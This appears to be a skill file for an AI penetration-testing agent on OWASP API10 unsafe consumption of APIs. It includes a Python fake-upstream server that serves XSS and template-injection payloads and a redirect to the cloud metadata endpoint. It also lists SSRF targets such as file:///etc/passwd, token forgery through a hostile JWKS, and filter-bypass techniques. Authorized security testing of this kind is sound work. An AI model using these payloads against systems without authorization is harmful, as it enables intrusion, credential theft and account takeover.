---
name: unsafe_api_consumption
description: OWASP API10:2023 unsafe consumption of APIs - targets that trust data, redirects and protocol behaviour from third-party or upstream services you can influence (importers, OAuth/SSO and OIDC providers, payment callbacks, link previews, oEmbed/Open Graph, enrichment APIs, git remotes, RSS/ICS feeds, LLM tool outputs) and the fake-upstream technique for proving it
---

# Unsafe consumption of APIs (OWASP API10:2023)

Applications treat responses from other services as trusted. If you can make the target talk to a server you control (or can edit data on a service it already talks to), you become the upstream. The bug is whatever the target does with that response: fetch URLs inside it, render it, store it, parse it unsafely, follow its redirects, believe its identity claims, or exhaust its own resources on it.

It is real when attacker-controlled upstream content reaches a security-relevant sink in the target: HTML rendering (stored XSS), a database or shell/template (injection), a second fetch (SSRF), a file write (traversal, symlink), an identity decision (account takeover), or a resource limit (DoS). It is noise when the upstream is a service that only the target operator controls, the output is escaped everywhere, or the "attack" requires compromising a large vendor.

The classic tester mistake is probing only what you send to the target. Here the vulnerable input is what the target receives back, so you must run the upstream yourself.

## Attack surface

Find every place the target acts as an HTTP/protocol client toward something with a URL, host or tenant that you can set or poison:

- **Import and migration**: "import from GitHub/GitLab/Bitbucket/URL/Jira/Trello/Notion/Confluence/Postman/OpenAPI/WordPress", bulk import of another instance (source instance URL + token), git remotes and mirrors, repository mirroring, CI template includes (`include: remote:`), package registries and proxies, Helm/OCI/Docker registry pulls. See `import_export_features`.
- **Identity providers**: OIDC discovery (`.well-known/openid-configuration`), `jwks_uri`, `userinfo`, SAML metadata URL, generic OAuth providers, SCIM, LDAP/IMAP/SMTP host fields, "bring your own IdP" per tenant. See `authentication_jwt`.
- **Callbacks and webhooks received by the target**: payment status notifications, KYC/verification results, shipping, e-sign, chat bots, Git hosting hooks. See `webhooks`.
- **Link previews and embeds**: Open Graph/Twitter card unfurlers, oEmbed endpoints, favicon/icon fetchers, RSS/Atom readers, ICS calendar subscriptions, image proxies, PDF/screenshot of URL.
- **Enrichment and reputation APIs**: company/person lookups, geo-IP, domain whois, email validation, address autocomplete, product catalogs, price feeds, spam/AV scanning results, translation, speech-to-text, OCR.
- **Marketplace and plugin ecosystems**: apps that register an API base URL, extension manifests, MCP/tool servers, LLM function-calling tools, RAG connectors, agent browsing. See `llm_prompt_injection`, `agentic_system_security`.
- **Partner/B2B integrations** that return lists, ids, URLs and HTML the target stores and later shows to its own users (admin panels are the juiciest renderers).
- **Server-to-server clients with weak TLS or redirect handling**: `verify=False`, `rejectUnauthorized:false`, `InsecureSkipVerify`, following redirects across hosts/schemes, `Authorization` forwarded on redirect, credentials sent to the host the response names.

## Detection: how to find consumption sinks

1. List features that take a host/URL/tenant/provider. In JS bundles and API schemas grep for `baseUrl`, `endpoint`, `server`, `host`, `issuer`, `metadata_url`, `import_url`, `source_url`, `instance_url`, `api_url`, `remote`, `feed`, `callback`.
2. For each, point it at an OAST host (`interactsh-client`) and confirm an inbound request: which method, path, headers (`Authorization`, `Cookie`, internal token headers), User-Agent, and whether TLS validation happens (try a self-signed cert via the local server below).
3. Then point it at your own fake upstream (next section), not just a listener. Return a realistic but hostile response and watch what the target does next.
4. Observe delayed sinks: items created from the upstream response appear later in other users' views, admin dashboards, emails, PDFs, exports and notifications.

| Hostile upstream response | Signal in the target |
|---|---|
| Fields containing `"><img src=x onerror=...>`, `<svg onload>`, `javascript:` in name/title/description/avatar/url | stored or reflected XSS when imported items render; also in emails, PDFs and admin panels |
| Fields with `'`, `"`, `${7*7}`, `{{7*7}}`, `#{7*7}`, `<%= 7*7 %>` | SQL error, SSTI result `49`, template evaluation (see `sql_injection`, `ssti`) |
| URL fields (`avatar_url`, `image`, `attachments[].url`, `og:image`, `archive_url`, `clone_url`, `next`, `callback`) pointing at your OAST host | second-hop fetch by the target, usually without the first-hop SSRF filter (see `ssrf`) |
| Same URL fields pointing at `http://169.254.169.254/`, `file:///etc/passwd`, `gopher://`, `http://[::]:22/` | internal reach or file read through the import pipeline |
| `301/302/307/308 Location:` to an internal URL, another scheme, or a path on a host that gets the stored credentials | redirect followed; `Authorization`/cookies replayed to the new host |
| Filenames like `../../x`, absolute paths, symlinks inside a returned archive, `.git` hooks in a cloned repo | arbitrary file write/read, execution on import |
| Pagination links (`next`, `Link: <...>; rel=next`) to an attacker URL | the target follows `next` blindly and sends credentials; endless pagination loops |
| Gigantic or never-ending body, huge integer, deep JSON/XML nesting, zip bomb, slow-drip response, infinite redirect chain | memory/CPU/thread exhaustion, missing size/time/depth limits (see `application_dos`) |
| Wrong `iss`/`aud`, `alg:none`, a `jwks` that signs your token, `email_verified:true` for a victim's email | login as someone else (see `authentication_jwt`, `account_takeover`) |
| IDs or amounts your server returns (`status:"paid"`, `amount:0`, `user.id` of the victim) | the target acts on claims without verifying them with the real provider |
| Content-Type or encoding mismatch (`text/html` for a JSON field, `charset=utf-7`) | rendered unsanitised, MIME sniffed |
| Certificate for another host, expired, self-signed | accepted = no TLS validation, so network attackers can do the same |

False positives: the request is made by your browser, not the target (OAST source IP is yours); the upstream data is shown only to you and is correctly escaped; the target is the vendor's own demo environment; the "trust" is an explicit admin-configured connector and only an admin can point it at you (still report if a low-privileged user can).

## Standing up a fake upstream in the sandbox

Run a small server you fully control and expose it with a public HTTPS URL so the target (which is not on your network) can reach it.

```bash
mkdir -p /workspace/pocs/upstream && cd /workspace/pocs/upstream
cat > up.py <<'PY'
import json, sys
from http.server import BaseHTTPRequestHandler, HTTPServer
LOG = open('/workspace/pocs/upstream/hits.log', 'a', buffering=1)
class H(BaseHTTPRequestHandler):
    def _log(self):
        n = int(self.headers.get('Content-Length') or 0)
        body = self.rfile.read(n).decode('utf-8', 'replace') if n else ''
        LOG.write(f"{self.command} {self.path}\n{self.headers}\n{body}\n---\n")
        return body
    def _send(self, code, obj=None, headers=None, raw=None):
        data = raw if raw is not None else json.dumps(obj).encode()
        self.send_response(code)
        for k, v in (headers or {}).items(): self.send_header(k, v)
        if raw is None: self.send_header('Content-Type', 'application/json')
        self.send_header('Content-Length', str(len(data)))
        self.end_headers(); self.wfile.write(data)
    def do_GET(self):
        self._log()
        if self.path.startswith('/redir'):
            return self._send(302, {}, {'Location': 'http://169.254.169.254/latest/meta-data/'})
        if self.path.startswith('/.well-known/openid-configuration'):
            base = f"https://{self.headers['Host']}"
            return self._send(200, {"issuer": base, "authorization_endpoint": base+"/auth",
                "token_endpoint": base+"/token", "userinfo_endpoint": base+"/userinfo",
                "jwks_uri": base+"/jwks"})
        if self.path.startswith('/item'):
            return self._send(200, {"id": 1, "name": "\"><img src=x onerror=alert(document.domain)>",
                "title": "{{7*7}}${7*7}", "avatar_url": "http://OAST_HOST/avatar.png",
                "attachments": [{"url": "http://OAST_HOST/att"}], "next": "http://OAST_HOST/next"})
        if self.path.startswith('/page.html'):
            html = b'<html><head><title>{{7*7}}</title><meta property="og:image" content="http://OAST_HOST/og"><meta property="og:title" content="<img src=x onerror=alert(1)>"></head></html>'
            return self._send(200, raw=html, headers={'Content-Type': 'text/html'})
        self._send(200, {"ok": True})
    do_POST = do_PUT = do_GET
HTTPServer(('0.0.0.0', int(sys.argv[1])), H).serve_forever()
PY
python3 up.py 8099 &
cloudflared tunnel --url http://localhost:8099 --no-autoupdate   # prints https://<random>.trycloudflare.com
```

- Give the printed `https://<random>.trycloudflare.com` to the target's import/integration/provider field. Read `hits.log` for exactly what the target sends (headers with tokens, internal hostnames, User-Agent and egress IPs).
- Edit `up.py` per test: serve a different body for the same path. A static git remote for importers: `git init --bare` and serve with `python3 -m http.server` (dumb HTTP protocol, run `git update-server-info` first) or `git daemon --export-all --base-path=/workspace/pocs/upstream/repos`. For SMTP/IMAP/FTP clients use a tiny socket server that replies with hostile protocol lines.
- For TLS validation checks, `cloudflared` presents a valid cert. To test "accepts any cert", run a self-signed HTTPS listener on a port reachable by the target (or use a tunnel that exposes TCP) and see if the target still connects.
- For OAuth/OIDC providers, also serve `/jwks` with a key you generate (`python -c "import jwt"`; `jwt_tool` exists in the sandbox), then mint tokens with the claims you want and check whether the target accepts them (`authentication_jwt`).
- Stop it with `pkill cloudflared; pkill -f up.py` when finished and do not leave public tunnels open.

## Exploitation

### 1. Second-hop SSRF and file read
Importers, unfurlers and enrichers frequently validate the user-supplied URL but not URLs inside what comes back. Return `og:image`, `avatar_url`, `attachments[].url`, `archive_url`, `next`, `clone_url`/`httpUrlToRepo`, `callback`, RSS `<enclosure>`, ICS `ATTACH`, oEmbed `thumbnail_url`/`html`, SVG `<image href>`. Point them at your OAST host first, then at internal targets and `file://` (see `ssrf`). GitLab's bulk import fetched `httpUrlToRepo` returned by the source instance and accepted `file://` URLs.

### 2. Stored injection through the upstream
Put XSS, SQLi, SSTI, CSV injection (`=HYPERLINK(...)`), CRLF and markdown/HTML payloads in every field the upstream returns that the target stores: names, titles, descriptions, labels, comments, emails, URLs, avatars, filenames, metadata. Check where it surfaces: other users' pages, admin consoles, notification emails, PDFs, exports, search indexes, logs viewers. Importers often skip the sanitiser used for user input because "the data comes from GitHub". Also test the target's own downstream integrations of the stored value.

### 3. Redirect and credential handling
Make the fake upstream answer with `302` to (a) an internal URL, (b) another scheme (`gopher://`, `file://`), (c) your own listener on a different host. Observe whether the target follows, re-validates, and whether `Authorization`, cookies or API keys it attached to the first call go to the second host. A redirect from a trusted-looking host is how SSRF filters and credential scoping both fail.

### 4. Archives, repositories and parsers
Importers that unpack or clone content from a source you control: tar/zip with `../` and symlinks (arbitrary file read/write, GitLab uploads pipeline and project import), JSON schemas with `$ref` to local files or URLs, XML (XXE, see `xxe`), YAML (`!!python/object`, see `insecure_deserialization`), git repos with malicious `.gitmodules`, hooks, config (`core.fsmonitor`, `http.proxy`), `git://`/`ext::` remotes, Dockerfile/CI includes. Treat every parser of upstream-provided structured data as a deserialisation sink.

### 5. Trust in identity or state claims
- OIDC/OAuth: a tenant-configurable provider, or `.well-known` fetched from an attacker domain, lets you set `jwks_uri`, `issuer` and endpoints; mint a token for any user. Look for per-tenant IdP configuration and "domain verified by DNS/HTTP" shortcuts, `email_verified` trusted blindly, `sub` not bound to the provider (see `account_takeover`, `authentication_jwt`).
- Payment and verification callbacks: the target accepts a "payment succeeded" or "KYC approved" message without re-querying the provider or checking signature, amount and order (see `webhooks`).
- Upstream decides authorisation: `scopes`, `roles`, `plan`, `is_admin` fields from userinfo/SCIM/Graph accepted verbatim.

### 6. Resource exhaustion from the upstream
No size, time, depth or count limits when reading the upstream: endless/very large response body, slow-drip responses holding worker threads, huge pagination (`next` forever), decompression bombs (`Content-Encoding: gzip` of a huge file), deeply nested JSON/XML, huge integers (Ruby FTP time parser with a 999,999,999-digit fractional part from a malicious server, #1165748). Prove with a small bounded test (one request, a few MB, measured time), never an actual outage (`application_dos`).

### 7. Protocol-level hostile servers
Clients of non-HTTP services trust the server banner and replies: MySQL `LOAD DATA LOCAL INFILE` request makes a client send local files to a malicious server (#171593), FTP PASV addresses redirect data connections to internal hosts, SMTP/IMAP banners and error strings are shown in the UI, LDAP referrals, WebSocket frames. If the product connects out to a user-supplied DB/mail/LDAP host, write a minimal server and test.

### 8. Chaining
Upstream URL to SSRF to metadata; upstream HTML to stored XSS in an admin panel to account takeover; fake IdP to login as any user; import archive to file write to code execution; rogue webhook source to feature unlock or state change; upstream-controlled `callback` to credential theft by redirect.

## Bypasses

- First-hop validation only: the URL you submit is allow-listed (`github.com`), but the response from it is not. Use any host that lets you serve content under an allow-listed domain (gist/raw, user pages, `*.vendor.com` open redirect) so the response is yours.
- The importer insists on a real provider shape: replicate the provider's API paths and JSON (copy responses from the real service and edit one field).
- Signature or token checks on the upstream response: replay a real signed response with one unsigned field changed (headers/fields outside the signed bytes), or point to an upstream account you own at the real provider and put hostile content in the data it holds (this works with no fake server: edit your GitHub repo name/description, your Jira issue text, your calendar event title, your website's `<title>`).
- Content filters on the first response: split across fields or deliver the payload on a second page (`next`) that the filter does not see.
- TLS pinning or host checks: use a hostname you own with a CNAME to the tunnel; `cloudflared` gives a valid cert for its own domain.
- Size caps on `Content-Length`: use chunked encoding without a length, or lie about the length.

## Tooling

`interactsh-client` for the first confirmation of outbound reach and for second-hop URLs; the fake upstream and `cloudflared tunnel --url http://localhost:8099` above; `python3 -m http.server 8088 -d /workspace/pocs` for static files; `curl -i`, `git`, `jwt_tool`, Python `http.server`/`socketserver`; Playwright `browser_*` to view where the stored payload renders (admin pages, emails via the app's inbox preview). Check `hits.log` after every action and record the egress IP/User-Agent so triagers see the target, not you.

## Proof standard

- `hits.log` excerpt showing the target's request to your upstream (method, path, headers incl. any credentials it sent).
- The hostile response you served (file in the evidence folder) and the resulting effect: screenshot/HAR of the stored XSS executing in a second user's context, the OAST hit from the second-hop fetch with the target source IP, the imported file contents, the login as another identity, or the measured resource impact with limits stated.
- Name the trust assumption that failed: "target fetched `avatar_url` from the response without applying its SSRF filter", "target followed 302 and sent the Authorization header to the new host".
- Use two of your own accounts for cross-user render; never plant payloads in other tenants' data.

## Triage reality

- High/critical: second-hop SSRF into internal services/metadata, file read or write on import, account takeover through a fake IdP, stored XSS in admin or other users' views, RCE via archive/repo handling.
- Medium: injection that needs a user to import your data, credentials forwarded to an attacker host, no TLS validation (only if a realistic network position is shown).
- Low/informative: the user can only attack themselves, the connector is admin-only and the admin must choose a malicious URL, theoretical DoS without a measured impact, "missing TLS verification" without a demonstrated impact, content you control being displayed to you.
- Programs often say "the integration is trusted". Counter with the exact trust boundary: a low-privilege user or an external party controls the upstream data, and show a victim other than yourself.

## Tells from disclosed reports

- **Source-instance responses are trusted.** GitLab BulkImports used `httpUrlToRepo` from the source instance's response and `UrlBlocker.validate!` allowed any scheme, so `file://` fetched local repositories (GitLab #1685822, 22k per the SSRF notes). The attacker plays the source GitLab.
- **Import archives as the hostile upstream.** GitLab project import JSON schema `$ref` handled by `open-uri` read local files (about 250 bytes of any file, and exposed the production DB connection information: #1132378); bulk-import `uploads.tar.gz` kept symlinks and allowed arbitrary file read (#1439593); an imported archive could replace other users' uploads (#534794); import created privileged service templates (#446585). Treat every importer tarball and JSON as attacker input.
- **GitHub import trusting provider-supplied namespace.** The import endpoint created a child group under an existing namespace and gave owner access (#301137); data coming through a provider flow still needs authorisation checks.
- **Second-hop fetches skip validation.** LINE's website preview validated the page URL but not `og:image`, so the image fetch reached internal resources (#1131608); Rocket.Chat oEmbed followed redirects unchecked (#3383079). Put the payload in the response, not the URL.
- **Signature verification that fetches first.** Nextcloud Circles fetched the attacker-provided `keyId` URL before trust was established, unauthenticated, with local addresses allowed (#3303283).
- **Webhook provider imitation.** WordCamp CampTix trusted a webhook whose invalid MAC still advanced the order, and whose `tix_payment_token` lived outside the signed bytes (#3941626); Shopify's official sample app deleted merchants on an unsigned `/uninstall` call (#3697491). See `webhooks`.
- **Malicious server attacks the client.** MySQL clients with `LOAD DATA LOCAL` sent chosen local files to a rogue server (#171593); Ruby's FTP client crashed on a 999,999,999-digit fraction from a malicious server (#1165748); curl reuse of Digest state leaked credentials to the next origin (#3793260). Libraries and SDKs inside the target can be the sink.
- **Embedded content runs in a privileged context.** Steam chat rendered whitelisted oEmbed (CodePen) inside a privileged client, and `steam://` links gave code execution (#411329).
- **Admin-plane chaining.** Managed Kubernetes features that call a user-supplied URL (admission webhook, StorageClass `resturl`) are upstream calls from the vendor control plane (Kubernetes reports in `ssrf`).
